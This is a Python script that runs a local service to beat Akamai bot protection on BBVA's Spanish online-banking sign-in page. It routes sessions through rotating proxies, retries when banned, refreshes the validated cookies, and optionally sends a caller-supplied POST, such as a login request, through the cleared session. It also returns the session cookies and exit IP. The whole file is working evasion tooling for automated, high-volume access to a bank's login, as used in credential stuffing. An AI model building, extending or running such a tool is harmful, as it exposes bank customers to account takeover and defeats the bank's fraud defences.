#!/usr/bin/env
import argparse
import json
import os
import re
import secrets
import socketserver
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import quote, urlparse

from curl_cffi import requests as cffi

_HERE = os.path.dirname(os.path.abspath(__file__))
for _cand in (_HERE, os.path.join(_HERE, "..", "AKAMAI"), os.path.join(_HERE, "..")):
    if _cand not in sys.path:
        sys.path.insert(0, _cand)

try:
    from requests import AkamaiRequestsSolver
except ImportError:
    sys.exit("[!] no se encuentra el solver. Copia requests.py junto a este archivo.")

TARGET_URL = "https://www.bbva.es/nimbus/signin.html"
DEFAULT_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36")
STICKY = os.environ.get("STICKY_SUFFIX", "-session-{token}")
MAX_CONCURRENT = int(os.environ.get("MAX_CONCURRENT", "20"))
MAX_ATTEMPTS = int(os.environ.get("MAX_ATTEMPTS", "5"))
MAX_POSTS = int(os.environ.get("MAX_POSTS", "5"))
TIMEOUT = float(os.environ.get("TIMEOUT", "30"))
BACKLOG = int(os.environ.get("BACKLOG", "256"))
REFRESCOS = int(os.environ.get("REFRESCOS", "2"))

_sem = threading.BoundedSemaphore(MAX_CONCURRENT)

AKAMAI_KEYS = ["bm_sz", "bm_z", "bm_sv", "bm_so", "bm_s", "bm_lso", "bm_mi", "_abck", "ak_bmsc"]
AKAMAI_ORDER = ["ak_bmsc", "_abck", "bm_sv", "bm_sz", "bm_mi", "bm_so", "bm_s", "bm_lso"]
SOPORTADAS_CHROME = {99, 100, 101, 104, 107, 110, 116, 119, 120, 123, 124, 131, 133, 136, 150}

RE_AKAM = re.compile(r"^(https?://[^/]+)/akam/(\d+)/([A-Za-z0-9]+)$")
_orig_post = cffi.Session.post


def _rewrite(url):
    base = url.split("?")[0]
    m = RE_AKAM.match(base)
    if m and not m.group(3).startswith("pixel_"):
        return f"{m.group(1)}/akam/{m.group(2)}/pixel_{m.group(3)}"
    return url


def _patched_post(self, url, *a, **kw):
    return _orig_post(self, _rewrite(url), *a, **kw)


cffi.Session.post = _patched_post


def imp_para(ua):
    if re.search(r"Firefox/(\d+)", ua or ""):
        return "firefox133"
    m = re.search(r"Chrome/(\d+)", ua or "")
    if m:
        v = int(m.group(1))
        if v in SOPORTADAS_CHROME:
            return f"chrome{v}"
        menores = [x for x in SOPORTADAS_CHROME if x <= v]
        if menores:
            return f"chrome{max(menores)}"
    return "chrome150"


def parse_proxy(p):
    if "://" in p:
        p = p.split("://", 1)[1]
    if "@" in p:
        auth, hp = p.rsplit("@", 1)
        u, pw = (auth.split(":", 1) + [""])[:2]
        h, port = hp.rsplit(":", 1)
        return h, int(port), (u, pw)
    parts = p.split(":")
    if len(parts) == 4:
        return parts[0], int(parts[1]), (parts[2], parts[3])
    if len(parts) == 2:
        return parts[0], int(parts[1]), None
    raise ValueError("proxy mal formado (host:port:user:pass)")


def flag(abck):
    m = re.search(r"~(-?\d+)~", abck or "")
    return m.group(1) if m else "?"


def _clean(v):
    return str(v).replace("\t", " ").replace("\n", " ").replace("\r", " ")


def _header(jar):
    """Solo cookies de Akamai, en orden."""
    return "; ".join(f"{k}={jar[k]}" for k in AKAMAI_ORDER if k in jar)


def netscape(cookies_obj, url):
    host = urlparse(url).hostname or ""
    secure = "TRUE" if url.startswith("https") else "FALSE"
    lines = ["# Netscape HTTP Cookie File", ""]
    jar = getattr(cookies_obj, "jar", None)
    if jar:
        for c in jar:
            try:
                if c.name not in AKAMAI_KEYS:
                    continue
                dom = _clean(getattr(c, "domain", "") or host)
                sub = "TRUE" if dom.startswith(".") else "FALSE"
                path = _clean(getattr(c, "path", "/") or "/")
                sec = "TRUE" if getattr(c, "secure", False) else "FALSE"
                exp = int(getattr(c, "expires", 0) or 0)
                lines.append(f"{dom}\t{sub}\t{path}\t{sec}\t{exp}\t{_clean(c.name)}\t{_clean(c.value)}")
            except Exception:
                continue
        if len(lines) > 2:
            return "\n".join(lines) + "\n"
    d = cookies_obj.get_dict()
    for k in AKAMAI_ORDER:
        if k in d:
            lines.append(f"{host}\tFALSE\t/\t{secure}\t0\t{_clean(k)}\t{_clean(d[k])}")
    return "\n".join(lines) + "\n"


def _vacio(ua, err, banned=False):
    return {"ok": False, "cookies": "", "nets": "", "ua": ua, "banned": banned,
            "err": err, "n": 0, "ip": "", "lss": False,
            "post_status": 0, "post_ct": "", "post_text": ""}


def solve(url, ua, raw_proxy, post_url=None, post_body=None, post_headers=None,
          extra_cookies=None, entry_url=None):
    h, port, creds = parse_proxy(raw_proxy)
    last_err = "sin intentos"
    banned = False

    for _ in range(1, MAX_ATTEMPTS + 1):
        token = secrets.token_hex(5)
        c = creds
        if creds:
            c = (creds[0], creds[1]) if ("-s-" in creds[0] or "-session-" in creds[0]) else (creds[0] + "-s-" + token, creds[1])
        purl = (f"http://{quote(c[0], safe='')}:{quote(c[1], safe='')}@{h}:{port}"
                if c else f"http://{h}:{port}")

        try:
            solver = AkamaiRequestsSolver(proxy=purl, verbose=False, ua=ua,
                                          impersonate=imp_para(ua))
        except Exception as e:
            last_err = f"solver: {type(e).__name__}: {e}"
            continue

        try:
            ok, abck, _ = solver.solve_session(
                target_url=url, entry_url=None,
                timeout=TIMEOUT, max_posts=MAX_POSTS)
        except Exception as e:
            last_err = f"{type(e).__name__}: {e}"
            continue

        if not ok:
            abck = solver.session.cookies.get_dict().get("_abck", "") or abck or ""
            banned = bool(getattr(solver, "sensor_rejected", False))
            last_err = ("BAN _abck~-1~" if banned
                        else f"timeout waiting for ~0~ (current flag: {flag(abck)})")
            continue

        try:
            v = solver.session.get(url, timeout=30)
            if "sec-if-cpt" in v.text:
                banned = True
                last_err = "cookie invalid (challenge still served)"
                continue
        except Exception as e:
            last_err = f"verify: {type(e).__name__}: {e}"
            continue

        for k, val in (extra_cookies or {}).items():
            try:
                solver.session.cookies.set(k, str(val), domain="bbva.es", path="/")
            except Exception:
                pass

        if entry_url:
            try:
                solver.session.get(entry_url, timeout=30)
            except Exception:
                pass
            time.sleep(0.3)

        for _ in range(REFRESCOS):
            try:
                solver.session.get(url, timeout=30)
            except Exception:
                pass
            time.sleep(0.3)

        jar = solver.session.cookies.get_dict()
        abck = jar.get("_abck", "") or abck or ""
        if "~0~" not in abck:
            last_err = f"_abck cayó tras refrescos (flag: {flag(abck)})"
            continue

        lss = bool(jar.get("LSESSION_340102"))

        try:
            ip = solver.session.get("https://api.ipify.org", timeout=15).text.strip()
        except Exception:
            ip = ""

        pstatus, pct, ptext = 0, "", ""
        if post_url:
            ph = dict(post_headers or {})
            if str(ph.get("contactid", "")).upper() in ("", "AUTO"):
                ph["contactid"] = jar.get("HTTP_CONTACTID") or secrets.token_hex(16)
            try:
                pr = solver.session.post(post_url, data=(post_body or "").encode(),
                                         headers=ph, timeout=TIMEOUT)
                pstatus, pct, ptext = pr.status_code, pr.headers.get("content-type", ""), pr.text[:4000]
            except Exception as e:
                pstatus, ptext = -1, f"{type(e).__name__}: {e}"

            jar = solver.session.cookies.get_dict()
            if "~0~" not in (jar.get("_abck") or abck):
                last_err = "el POST tumbó el _abck"
                continue

        return {"ok": True, "cookies": _header(jar), "nets": netscape(solver.session.cookies, url),
                "ua": getattr(solver, "ua", ua) or ua, "banned": False, "err": "",
                "n": sum(1 for k in AKAMAI_ORDER if k in jar), "ip": ip, "lss": lss,
                "post_status": pstatus, "post_ct": pct, "post_text": ptext}

    return _vacio(ua, last_err, banned)


class Server(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True
    request_queue_size = BACKLOG

    def handle_error(self, request, client_address):
        exc = sys.exc_info()[1]
        if isinstance(exc, (ConnectionResetError, BrokenPipeError, ConnectionAbortedError)):
            return
        super().handle_error(request, client_address)


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "local-solver"

    def setup(self):
        super().setup()
        try:
            self.connection.setsockopt(socketserver.socket.IPPROTO_TCP,
                                       socketserver.socket.TCP_NODELAY, 1)
        except Exception:
            pass

    def _send(self, code, obj, ua="", extra=None):
        body = json.dumps(obj, ensure_ascii=True, separators=(",", ":")).encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "keep-alive")
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-AKM-UA", (ua or DEFAULT_UA)[:500])
        self.send_header("X-AKM-COOKIES", (obj.get("cookies") or "-")[:7500])
        self.send_header("X-AKM-N", str(obj.get("n") or 0))
        self.send_header("X-AKM-IP", (obj.get("ip") or "-")[:60])
        self.send_header("X-AKM-LSS", "1" if obj.get("lss") else "0")
        self.send_header("X-AKM-POST", str(obj.get("post_status") or 0))
        self.send_header("X-AKM-OK", "1" if obj.get("success") else "0")
        self.send_header("X-AKM-BAN", "1" if obj.get("banned") else "0")
        if obj.get("error"):
            self.send_header("X-AKM-ERR", str(obj["error"])[:200].replace("\r", " ").replace("\n", " "))
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        try:
            self.wfile.write(body)
        except (BrokenPipeError, ConnectionResetError):
            pass

    def log_message(self, fmt, *a):
        print(f"[{time.strftime('%H:%M:%S')}] {self.address_string()} {fmt % a}", flush=True)

    def do_GET(self):
        if self.path.startswith("/health"):
            self._send(200, {"success": True, "busy": MAX_CONCURRENT - _sem._value,
                             "max": MAX_CONCURRENT})
        else:
            self._send(404, {"success": False, "cookies": "", "error": "usa POST /"})

    def do_POST(self):
        t0 = time.perf_counter()
        raw_proxy = (self.headers.get("X-TP-PROXY") or self.headers.get("x-tp-proxy") or "").strip()
        hdr_url = (self.headers.get("X-TP-URL") or "").strip()
        hdr_ua = (self.headers.get("X-TP-USERAGENT") or "").strip()

        try:
            n = int(self.headers.get("Content-Length") or 0)
            data = json.loads(self.rfile.read(n) or b"{}")
            if not isinstance(data, dict):
                data = {}
        except Exception:
            data = {}

        url = (hdr_url or data.get("URL") or data.get("url") or TARGET_URL).strip()
        ua = (hdr_ua or data.get("USERAGENT") or data.get("user_agent") or DEFAULT_UA).strip()
        entry = (data.get("URL_ENTRADA") or data.get("ENTRY_URL") or "").strip() or None
        post_url = (data.get("POST_URL") or "").strip() or None
        post_body = data.get("POST_BODY") or ""
        post_headers = data.get("POST_HEADERS") or {}
        extra = data.get("COOKIES") or {}

        if not raw_proxy:
            self._send(400, {"success": False, "cookies": "", "ua": ua,
                             "error": "falta cabecera X-TP-PROXY"}, ua=ua)
            return

        if not _sem.acquire(blocking=False):
            self._send(429, {"success": False, "cookies": "", "ua": ua,
                             "error": "busy, retry later"}, ua=ua)
            return

        try:
            res = solve(url, ua, raw_proxy, post_url, post_body, post_headers, extra, entry)
        except Exception as e:
            res = _vacio(ua, f"{type(e).__name__}: {e}")
        finally:
            _sem.release()

        ms = round((time.perf_counter() - t0) * 1000, 1)
        print(f"  -> {'OK' if res['ok'] else 'FAIL'} {url} ({ms} ms, {res['n']} akamai, "
              f"lss={res['lss']}, post={res['post_status']})"
              f"{'' if res['ok'] else ' :: ' + (res['err'] or '')}", flush=True)

        obj = {"success": bool(res["ok"] and res["cookies"]),
               "cookies": res["cookies"], "ua": res["ua"], "ip": res["ip"],
               "lss": res["lss"], "banned": res["banned"], "n": res["n"],
               "post_status": res["post_status"], "post_ct": res["post_ct"],
               "post_text": res["post_text"],
               "error": None if res["ok"] else (res["err"] or "no cookies"),
               "ms": ms}
        self._send(200 if obj["success"] else 502, obj, ua=res["ua"])


def main():
    global _sem, MAX_CONCURRENT

    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8085)
    ap.add_argument("--max", type=int, default=MAX_CONCURRENT)
    a = ap.parse_args()

    MAX_CONCURRENT = a.max
    _sem = threading.BoundedSemaphore(MAX_CONCURRENT)

    srv = Server((a.host, a.port), Handler)
    print(f"[*] escuchando en http://{a.host}:{a.port}")
    print(f"[*] max={MAX_CONCURRENT} attempts={MAX_ATTEMPTS} refrescos={REFRESCOS} sticky={STICKY}")
    srv.serve_forever()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
